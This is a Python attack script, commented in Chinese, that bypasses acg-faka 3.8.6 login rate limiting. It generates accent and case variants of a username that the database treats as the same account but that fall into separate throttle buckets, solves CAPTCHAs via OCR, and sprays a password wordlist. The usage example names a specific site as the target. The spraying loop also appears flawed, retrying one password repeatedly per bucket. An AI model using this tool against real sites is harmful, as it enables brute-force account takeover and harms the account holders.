#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
acg-faka 3.8.6 登录限流键 vs DB 比对口径不一致 —— 重音变体分桶绕过

原理：
  app/Controller/User/Api/Authentication.php
      $userThrottleKey = md5(strtolower($username));   // 只 ASCII 小写化 + trim
  用户表 username 列：utf8mb4_general_ci              // 重音/大小写不敏感等值比较
  => "hcartxworker001" 与 "hcartxworkér001" 命中同一行，但落在两个不同的限流桶。
     每个变体桶各自 10 次 / 300s。

用法：
  python3 acg_faka_login_throttle_fold_bypass.py \
      --base https://www.holy-card.com \
      --user  <已知存在的账号名> \
      --pass  <正确口令|REDACTED> \
      --wordlist words.txt \
      --verify-only        # 只做第 2 步归一化验证，不消耗爆破预算

依赖：requests + PIL（验证码用站内 /assets/common/fonts/font.ttf 做模板匹配，
      也可换成 ddddocr 等现成方案）。
"""

import argparse
import itertools
import random
import string
import time
from typing import Optional

import requests

ACCENTS = "éèêëēĕėěȅȇȩẹẻẽếềểễệ"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")

THROTTLE_MSG = "登录尝试过于频繁"
FAIL_MSG = "账号或密码错误"
OK_MSG = "登录成功"


class Faka:
    def __init__(self, base: str, proxy: Optional[str] = None):
        self.base = base.rstrip("/")
        self.s = requests.Session()
        self.s.headers.update({
            "User-Agent": UA,
            "X-Requested-With": "XMLHttpRequest",
            "Referer": self.base + "/user/login",
            "Origin": self.base,
        })
        self.proxies = {"http": proxy, "https": proxy} if proxy else None

    # ---------- 验证码 ----------
    def captcha(self) -> bytes:
        """GET /user/captcha/image?action=login -> PNG bytes（同时刷 ACG-SHOP 会话）"""
        r = self.s.get(f"{self.base}/user/captcha/image",
                       params={"action": "login"},
                       proxies=self.proxies, timeout=20)
        r.raise_for_status()
        return r.content

    # ---------- 登录 ----------
    def login(self, username: str, password: str, captcha_code: str) -> dict:
        r = self.s.post(
            f"{self.base}/user/api/authentication/login",
            data={"username": username,
                  "password": password,
                  "captcha": captcha_code},
            proxies=self.proxies, timeout=20,
        )
        try:
            return r.json()
        except Exception:
            return {"code": -1, "msg": r.text[:200]}


# ---------- 变体生成 ----------
def variants(username: str, max_n: int = 40):
    """对同一账号等价的写法（utf8mb4_general_ci 折叠范围）"""
    yield username                     # 规范拼写
    yield username.upper()             # 全大写
    yield username + " "               # 尾空格（大多数 DB 等值比较仍折叠）
    for i, ch in enumerate(username):
        if ch.lower() in string.ascii_lowercase:
            for a in ACCENTS:
                yield username[:i] + a + username[i + 1:]
                if max_n <= 0:
                    return
                max_n -= 1


def ocr_png(png: bytes) -> str:
    """占位：站内 font.ttf 模板匹配命中率≈100%。
    实际实现见 /opt/artex/data/tasks/9/i1057/ocr3.py；也可换 ddddocr。"""
    raise NotImplementedError("接你自己的 OCR（模板匹配 / ddddocr）")


def probe_ok(resp: dict) -> bool:
    return resp.get("code") == 200 or OK_MSG in str(resp.get("msg", ""))


def probe_throttled(resp: dict) -> bool:
    return THROTTLE_MSG in str(resp.get("msg", ""))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="https://<target>")
    ap.add_argument("--user", required=True, help="已知存在的账号名")
    ap.add_argument("--pass", dest="password", default="", help="已知正确口令")
    ap.add_argument("--wordlist", help="待试口令列表（每行一条）")
    ap.add_argument("--proxy", default=None, help="http://host:port（有就填）")
    ap.add_argument("--verify-only", action="store_true",
                    help="只验证归一化是否成立（1 发）")
    ap.add_argument("--per-bucket", type=int, default=10,
                    help="每个变体桶最多尝试次数（默认 10）")
    args = ap.parse_args()

    c = Faka(args.base, args.proxy)

    # 第 1 步：验证归一化生效（证明变体命中同一账号）
    v = next(iter([x for x in variants(args.user) if x != args.user]))
    resp = c.login(v, args.password, ocr_png(c.captcha()))
    if args.password and not probe_ok(resp):
        print(f"[!] 归一化未生效或口令不对：{v!r} -> {resp}")
        print("    可能是 username 列非 accent-insensitive（utf8mb4_bin/0900_as_cs），"
              "本条手法不适用；也可能账号不存在。")
        return
    print(f"[+] 归一化生效：{v!r} 与规范拼写命中同一账号 -> {resp}")
    if args.verify_only:
        return

    if not args.wordlist:
        print("[i] 未给 --wordlist，仅完成验证。")
        return

    words = [w.strip() for w in open(args.wordlist, encoding="utf-8")
             if w.strip()]

    # 第 3~4 步：按变体分桶轮转喷洒
    buckets = list(itertools.islice(variants(args.user), 1, None))
    idx = 0
    for w in words:
        bu = buckets[idx % len(buckets)]
        used = 0
        while used < args.per_bucket:
            resp = c.login(bu, w, ocr_png(c.captcha()))
            used += 1
            if probe_ok(resp):
                print(f"[HIT] {bu!r} / {w!r} -> {resp}")
                return
            if probe_throttled(resp):
                print(f"[~] 桶 {bu!r} 已限流，切换下一个变体")
                break
            time.sleep(0.8)
        idx += 1
        if idx % len(buckets) == 0:
            print("[i] 一轮变体用尽，等待 300s 窗口重置…")
            time.sleep(300)

    print("[-] 字典跑完未命中。")


if __name__ == "__main__":
    main()